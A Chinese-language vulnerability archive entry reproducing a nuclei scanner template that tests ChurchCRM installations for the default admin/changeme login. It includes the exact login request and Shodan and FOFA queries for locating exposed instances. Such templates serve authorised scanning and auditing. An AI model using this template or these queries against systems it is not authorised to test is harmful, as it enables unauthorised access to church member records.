---
title: 'churchcrm-default-login: ChurchCRM - Default Login'
cve: ''
severity: 高危
type: ''
vendor: churchcrm
product: ChurchCRM
published: '2025-11-07'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/churchcrm/churchcrm-default-login.yaml
biupoc_url: https://poc.biu.life/ti/ZNlS8eNn0aX96MnyTkSQMYHRDMSKI27uAI7vuPHFKgeGKn5_LFehP6ADLvHQ-xJYfdxgGTDfPQ90GwOBatr_ag
references:
- https://github.com/ChurchCRM/CRM/issues/1006
- https://churchcrm.io/faq.html
- https://docs.churchcrm.io/getting-started/first-run
- https://github.com/ChurchCRM/CRM/issues/3952
- https://docs.churchcrm.io/administration/faqs
- https://hub.docker.com/r/churchcrm/crm/
- https://s4e.io/tools/churchcrm-default-login-scanner
- https://cve.imfht.com/poc_detail/220d4c2e058a93c0ed43bf3244f828d4d5747637?lang=en
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.churchcrm.io/
---

# churchcrm-default-login: ChurchCRM - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ZNlS8eNn0aX96MnyTkSQMYHRDMSKI27uAI7vuPHFKgeGKn5_LFehP6ADLvHQ-xJYfdxgGTDfPQ90GwOBatr_ag) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ChurchCRM
- **收录日期**：2025-11-07
- **PoC 状态**：Public

## 描述

ChurchCRM contains a default login vulnerability.

## PoC

```yaml
id: churchcrm-default-login

info:
  name: ChurchCRM - Default Login
  author: Kazgangap
  severity: high
  description: |
    ChurchCRM contains a default login vulnerability.
  reference:
    - https://github.com/ChurchCRM/CRM
  metadata:
    vendor: churchcrm
    product: churchcrm
    shodan-query: http.title:"churchcrm"
    fofa-query: app="churchcrm"
  tags: default-login,churchcrm,vuln

http:
  - raw:
      - |
        POST /session/begin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        User={{username}}&Password={{password}}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - changeme

    host-redirects: true

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "ChurchCRM", "Dashboard", "Change Password")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100961e0765ac4294309f6e3c5b483298cb91ad03da050bb65fb01964177fb9187102207fa2cd0ed6186d94f03add4656458f2b7e25b45c24fe0c611028a13f364ddc6f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_churchcrm-default-login-churchcrm-default-login.yaml`](../../pocs/2025/2025_churchcrm-default-login-churchcrm-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/churchcrm/churchcrm-default-login.yaml
- https://github.com/ChurchCRM/CRM/issues/1006
- https://churchcrm.io/faq.html
- https://docs.churchcrm.io/getting-started/first-run
- https://github.com/ChurchCRM/CRM/issues/3952
- https://docs.churchcrm.io/administration/faqs
- https://hub.docker.com/r/churchcrm/crm/
- https://s4e.io/tools/churchcrm-default-login-scanner
- https://cve.imfht.com/poc_detail/220d4c2e058a93c0ed43bf3244f828d4d5747637?lang=en
- https://github.com/projectdiscovery/nuclei-templates
- https://docs.churchcrm.io/
